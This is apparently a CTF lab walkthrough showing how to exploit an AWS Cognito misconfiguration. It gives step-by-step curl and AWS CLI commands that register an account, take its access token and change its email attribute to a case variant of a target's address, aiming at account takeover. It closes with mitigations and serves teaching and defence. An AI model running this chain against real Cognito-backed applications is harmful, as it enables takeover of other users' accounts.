---
title: HackSmarter - Incognito Travel
author: NeoVirex
categories: [CTF]
tags: [CTF, HackSmarter, AWS, Cognito]
render_with_liquid: false
media_subpath: /images/hacksmarter/hacksmarter_Incognito-Travel
image:
  path: room.webp

description: "An AWS Cognito security challenge involving writable user attributes, email case manipulation, identity confusion, and potential account takeover."
---

## HackSmarter – Incognito Travel Walkthrough

### Objective and Scope

The objective was to investigate an AWS Cognito misconfiguration that could potentially allow account takeover by manipulating email attributes.

Target account:

```text
cory@hacksmarter.hsm
```

## 1. Understanding the Environment

![Application architecture](img1.png)

The application uses AWS API Gateway for application requests and Amazon Cognito for authentication.

Important information:

```text
Region: us-east-1
User Pool: us-east-1_ykL5R53qF
Target: cory@hacksmarter.hsm
```

## 2. Understanding the Vulnerability

![Cognito vulnerability](img3.png)

![Cognito User Pool](img2.png)

The vulnerability involves three concepts:

**Cognito User Pools:** Manage user accounts and authentication tokens.

**Email vs. sub:** The `email` attribute can change, while `sub` is the unique Cognito user identifier.

**Email case manipulation:** The application may convert emails to lowercase before searching for users.

For example:

```text
CORY@hacksmarter.hsm
cory@hacksmarter.hsm
```

If the application identifies users using normalized email addresses instead of Cognito's unique `sub`, this may result in an identity mismatch.

## 3. Account Registration

I first tried registering an existing account:

```bash
curl -sS -X POST 'https://3850ffwmvi.execute-api.us-east-1.amazonaws.com/register' -H 'Content-Type: application/json' -d '{"email":"agent@hacksmarter.hsm","password":"<PASSWORD>"}'
```

Output:

```json
{
  "message": "Failed: User account already exists"
}
```

I then created a new account using a unique email.

```bash
EMAIL="neo-$(date +%s)@hacksmarter.hsm"
PASSWORD='<TEST_PASSWORD>'
API='https://3850ffwmvi.execute-api.us-east-1.amazonaws.com'
```

Registration:

```bash
curl -sS -X POST "$API/register" -H 'Content-Type: application/json' -d "$(jq -n --arg email "$EMAIL" --arg password "$PASSWORD" '{email:$email,password:$password}')"
```

Output:

```json
{
  "message": "Registration Successful."
}
```

## 4. Login and Obtain an Access Token

I authenticated using the newly created account.

```bash
AUTH=$(curl -sS -X POST "$API/login" -H 'Content-Type: application/json' -d "$(jq -n --arg email "$EMAIL" --arg password "$PASSWORD" '{email:$email,password:$password}')")
```

Extract the access token:

```bash
TOKEN=$(printf '%s' "$AUTH" | jq -r '.tokens.access_token // empty')
```

Verify:

```bash
test -n "$TOKEN" && echo "[+] Access token obtained" || echo "[-] Login failed or token missing"
```

Output:

```text
[+] Access token obtained
```

The login response contained ID and access tokens. Their values are omitted.

## 5. Inspect the Cognito Identity

I used AWS CLI to inspect my authenticated account.

```bash
aws cognito-idp get-user --region us-east-1 --access-token "$TOKEN"
```

This returned the account's email and unique `sub`.

## 6. Modify the Email Attribute

This was the main exploitation step.

I changed my account's email to a case-variant of Cory's email.

```bash
aws cognito-idp update-user-attributes --region us-east-1 --access-token "$TOKEN" --user-attributes Name=email,Value=CORY@hacksmarter.hsm
```

Output:

```json
{
  "CodeDeliveryDetailsList": [
    {
      "Destination": "C***@h***", "DeliveryMedium": "EMAIL", "AttributeName": "email"
    }
  ]
}
```

Cognito returned email delivery information, indicating that a verification message was sent.

## 7. Verify the Modification

I queried Cognito again:

```bash
aws cognito-idp get-user --region us-east-1 --access-token "$TOKEN"
```

Output:

```json
{
  "Username": "<USER_SUB>", "UserAttributes": [
    {
      "Name": "email", "Value": "CORY@hacksmarter.hsm"
    },
    {
      "Name": "sub", "Value": "<USER_SUB>"
    }
  ]
}
```

The email was successfully modified, while the `sub` remained unchanged.

This confirmed that I had changed my own Cognito email attribute without changing my underlying identity.

## 8. Expected Account Takeover

The expected next step was to test whether the application mapped the modified email to Cory's account.

```text
Email:    cory@hacksmarter.hsm
Password: <TEST_PASSWORD>
```
The intended attack flow:
```text
Attacker Account
- Obtain Access Token
- Modify Email Attribute
- CORY@hacksmarter.hsm
- Application Lowercases Email
- cory@hacksmarter.hsm
- Potential Account Takeover
```

**Note:** The captured output confirms successful Cognito attribute modification, but the final login as Cory and flag retrieval were not included in my evidence.
![Cognito User Pool](img4.png)
## 9. Mitigation

Recommended security fixes:

- Use Cognito's `sub` as the permanent user identifier.
- Restrict email attribute modification.
- Require email verification before trusting updated addresses.
- Monitor suspicious attribute changes using AWS CloudTrail.

## 10. Conclusion

This challenge demonstrates how AWS Cognito attribute manipulation and improper application-level identity handling can create an account takeover vulnerability.

Key techniques:

- AWS Cognito enumeration
- Access token authentication
- User attribute modification
- Email case manipulation
- Identity confusion
- Application-level account mapping

The main lesson is to use immutable user identifiers instead of mutable email addresses when associating authenticated users with application accounts.

### References

- [Cobalt – Full Account Takeover via AWS Cognito Misconfiguration](https://www.cobalt.io/blog/full-account-takeover-via-aws-cognito-misconfiguration)
- [AWS Cognito – UpdateUserAttributes](https://docs.aws.amazon.com/cognito-user-identity-pools/latest/APIReference/API_UpdateUserAttributes.html)